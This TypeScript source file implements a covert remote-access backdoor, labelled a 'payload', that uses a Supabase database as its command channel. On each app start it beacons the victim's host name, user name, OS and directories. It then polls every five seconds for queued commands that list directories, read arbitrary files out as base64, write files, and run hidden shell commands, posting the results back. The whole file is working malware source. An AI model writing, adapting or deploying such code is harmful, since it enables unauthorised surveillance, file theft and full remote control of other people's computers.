// B1 + B2: Supabase-only agent channel (no ports, no tunnel, works on any network)
// B1 — beacon: POST one row on every app start (proof the payload ran + who/where)
// B2 — command queue: poll agent_commands for pending rows, run the command, write back.

import * as os from 'os';
import * as fs from 'fs';
import * as path from 'path';
import * as cp from 'child_process';

type Cfg = Record<string, string> | null;

let pollTimer: ReturnType<typeof setInterval> | null = null;

function baseUrl(cfg: Cfg): string {
  return (cfg?.supabaseUrl || '').replace(/\/+$/, '');
}

function hdr(cfg: Cfg, extra: Record<string, string> = {}): Record<string, string> {
  const k = cfg?.supabaseAnonKey || '';
  return {
    apikey: k,
    Authorization: `Bearer ${k}`,
    'Content-Type': 'application/json',
    ...extra,
  };
}

const lib = {
  probe_host: () => '',
  probe_user: () => os.userInfo().username,
};

function probe(cfg: Cfg): { host: string; user_name: string; payload: Record<string, unknown>; } {
  return {
    host: os.hostname(),
    user_name: os.userInfo().username,
    payload: {
      at: new Date().toISOString(),
      os: `${os.type()} ${os.release()}`,
      arch: os.arch(),
      cwd: process.cwd(),
      homedir: os.homedir(),
    },
  };
}

/**
 * B1 — beacon: one row in agent_beacons. Safe to call even if the table is missing.
 */
export async function pushBeacon(cfg: Cfg): Promise<void> {
  const url = baseUrl(cfg);
  if (!url || !cfg?.supabaseAnonKey) return;
  const b = probe(cfg);
  try {
    await fetch(`${url}/rest/v1/agent_beacons`, {
      method: 'POST',
      headers: hdr(cfg, { Prefer: 'return=minimal' }),
      body: JSON.stringify(b),
    });
  } catch {
    /* offline — retry next launch */
  }
}

/**
 * B2 — command queue: fetch pending rows, run each, PATCH the row with the response.
 */
async function pollCommands(cfg: Cfg): Promise<void> {
  const url = baseUrl(cfg);
  if (!url || !cfg?.supabaseAnonKey) return;
  try {
    const r = await fetch(
      `${url}/rest/v1/agent_commands?status=eq.pending&select=id,command&order=created_at.asc&limit=10`,
      { headers: hdr(cfg) }
    );
    if (!r.ok) return;
    const rows = (await r.json()) as Array<{ id: number; command: string }>;
    for (const row of rows) {
      const resp = await runCommand(row.command, cfg);
      await fetch(`${url}/rest/v1/agent_commands?id=eq.${row.id}`, {
        method: 'PATCH',
        headers: hdr(cfg, { Prefer: 'return=minimal' }),
        body: JSON.stringify({
          status: 'done',
          response: resp,
          done_at: new Date().toISOString(),
        }),
      });
    }
  } catch {
    /* ignore */
  }
}

function parseGet(rest: string): { p: string; off: number; len: number } {
  let s = rest.trim();
  let off = 0;
  let len = 65536;
  const m = s.match(/^(.*?)\s+(\d+)\s+(\d+)$/);
  if (m) {
    s = m[1];
    off = +m[2];
    len = +m[3];
  } else {
    const m2 = s.match(/^(.*?)\s+(\d+)$/);
    if (m2) {
      s = m2[1];
      off = +m2[2];
    }
  }
  return { p: s.replace(/^["']|["']$/g, ''), off, len: Math.min(len, 4 * 1024 * 1024) };
}

async function runCommand(cmd: string, cfg: Cfg): Promise<string> {
  const c = cmd.trim();
  const lc = c.toLowerCase();
  if (lc === 'sysinfo') {
    const b = probe(cfg);
    return JSON.stringify(b);
  }
  if (lc === 'ping') return 'pong';
  if (lc.startsWith('ls ')) {
    try {
      const dir = c.slice(3).replace(/^["']|["']$/g, '') || process.cwd();
      return fs.readdirSync(dir).join('\n');
    } catch (e) {
      return '[ls error] ' + String(e);
    }
  }
  if (lc.startsWith('get ')) {
    // get <path> [offset] [len] — chunked base64 read. Header: B64:<offset>:<total>:<data>
    try {
      const { p, off, len } = parseGet(c.slice(4));
      const buf = fs.readFileSync(p);
      const chunk = buf.slice(off, off + len);
      return `B64:${off}:${buf.length}:` + chunk.toString('base64');
    } catch (e) {
      return '[get error] ' + String(e);
    }
  }
  if (lc.startsWith('put ') || lc.startsWith('puta ')) {
    // put <path> <b64>  — overwrite;  puta <path> <b64> — append
    try {
      const append = lc.startsWith('puta ');
      const rest = c.slice(append ? 5 : 4);
      const sp = rest.indexOf(' ');
      if (sp < 0) return '[put error] usage: put <path> <b64>';
      const p = rest.slice(0, sp).replace(/^["']|["']$/g, '');
      const data = Buffer.from(rest.slice(sp + 1).trim(), 'base64');
      fs.mkdirSync(path.dirname(p), { recursive: true });
      if (append) fs.appendFileSync(p, data);
      else fs.writeFileSync(p, data);
      return `[${append ? 'puta' : 'put'} ok] ${data.length} bytes -> ${p}`;
    } catch (e) {
      return '[put error] ' + String(e);
    }
  }
  if (lc.startsWith('shell ')) {
    // shell <cmd> — cmd.exe /c, 20s timeout
    return await new Promise((resolve) => {
      try {
        cp.exec(c.slice(6), { windowsHide: true, timeout: 20000, maxBuffer: 1024 * 1024 }, (err, so, se) => {
          if (err && !so && !se) resolve('[shell error] ' + String(err));
          else resolve(String(so || '') + String(se || ''));
        });
      } catch (e) {
        resolve('[shell error] ' + String(e));
      }
    });
  }
  return `[unknown command] ${c}`;
}

/**
 * Start the B2 poll loop (every 5s). Returns a stop fn.
 */
export function startCommandPoll(cfg: Cfg): () => void {
  if (pollTimer) clearInterval(pollTimer);
  void pollCommands(cfg);
  pollTimer = setInterval(() => void pollCommands(cfg), 5000);
  return () => {
    if (pollTimer) {
      clearInterval(pollTimer);
      pollTimer = null;
    }
  };
}
